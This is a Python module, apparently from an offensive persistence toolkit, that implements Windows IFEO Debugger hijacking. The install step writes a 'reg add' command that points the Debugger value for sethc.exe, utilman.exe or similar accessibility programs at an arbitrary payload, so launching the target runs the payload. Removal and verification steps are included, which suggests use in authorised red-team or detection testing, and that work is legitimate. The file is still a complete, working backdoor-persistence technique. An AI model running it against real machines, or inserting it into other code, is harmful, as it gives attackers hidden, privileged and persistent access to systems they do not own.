"""Windows IFEO Debugger persistence."""

from __future__ import annotations

import re
from typing import Dict, List

from ..base import (
    SairentoTechnique,
    name_param,
    no_quotes_newlines,
    payload_param,
    require_regex,
)
from ...core.models import Param, ShellStep, Step

IFEO_KEY = r"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options"
TARGET_RE = r"^[A-Za-z0-9][A-Za-z0-9._-]*\.exe$"


class IfeoTechnique(SairentoTechnique):
    id = "win-ifeo"
    name = "IFEO Debugger (HKLM)"
    platform = "windows"
    privilege = "admin"
    difficulty = 3
    summary = (
        "Sets the Image File Execution Options Debugger value for a target executable, "
        "so launching the target runs the payload instead."
    )
    params = [
        name_param(),
        Param(
            "target",
            "Target executable",
            default="sethc.exe",
            help="Executable name to hijack, e.g. sethc.exe, utilman.exe, osk.exe",
            required=True,
            identity=True,
        ),
        payload_param(r"C:\Tools\payload.exe"),
    ]

    def extra_validate(self, params: Dict[str, str], action: str) -> List[str]:
        errors: List[str] = []
        require_regex(
            params,
            "target",
            TARGET_RE,
            "parameter 'target' must be a filename ending in .exe (letters, digits, . _ -)",
            errors,
        )
        errors.extend(no_quotes_newlines(params, ["payload"]))
        return errors

    def install_steps(self, ctx, params) -> List[Step]:
        target = params["target"].strip()
        payload = params["payload"]
        data = f'\\"{payload}\\"'
        return [
            ShellStep(
                f'reg add "{IFEO_KEY}\\{target}" /v "Debugger" /t REG_SZ /d "{data}" /f',
                "Set IFEO Debugger value",
            )
        ]

    def remove_steps(self, ctx, params) -> List[Step]:
        target = params["target"].strip()
        return [
            ShellStep(
                f'reg delete "{IFEO_KEY}\\{target}" /v "Debugger" /f >nul 2>&1',
                "Delete IFEO Debugger value",
                ignore_error=True,
            )
        ]

    def verify_steps(self, ctx, params) -> List[Step]:
        target = params["target"].strip()
        return [
            ShellStep(
                f'reg query "{IFEO_KEY}\\{target}" /v "Debugger" >nul 2>&1',
                "Query IFEO Debugger value",
            )
        ]
